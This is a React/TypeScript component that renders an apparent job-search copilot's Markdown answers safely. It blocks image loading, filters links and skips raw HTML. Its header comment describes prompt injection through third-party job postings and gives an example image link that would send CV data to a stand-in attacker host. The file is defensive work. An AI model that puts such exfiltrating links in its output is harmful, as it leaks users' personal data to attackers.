import ReactMarkdown, { type Components } from 'react-markdown';
import { Link } from 'react-router';
import remarkGfm from 'remark-gfm';
import { safeAnswerHref } from './safeHref';

/**
 * The copilot reads job postings that third parties wrote, so its answer may carry text planted in
 * one. Two things keep such text from reaching out on its own:
 * - Images are never loaded. A planted `![](https://attacker.example/?cv=…)` would otherwise make the
 *   browser send whatever the model put in the address the moment the answer renders. The alt text
 *   is shown instead.
 * - Links work only for web addresses and the app's own pages, and external ones open in a new tab
 *   without a referrer. A click is the user's choice; nothing is fetched until then.
 * Raw HTML is never rendered.
 */
const components: Components = {
  a: ({ href, children }) => {
    const safe = safeAnswerHref(href);
    if (!safe) return <span>{children}</span>;
    return safe.startsWith('/') ? (
      <Link to={safe}>{children}</Link>
    ) : (
      <a href={safe} target="_blank" rel="noopener noreferrer">
        {children}
      </a>
    );
  },
  img: ({ alt }) => (alt ? <span>{alt}</span> : null),
};

export function Markdown({ text }: { text: string }) {
  return (
    <div className="prose-answer">
      <ReactMarkdown remarkPlugins={[remarkGfm]} components={components}>
        {text}
      </ReactMarkdown>
    </div>
  );
}
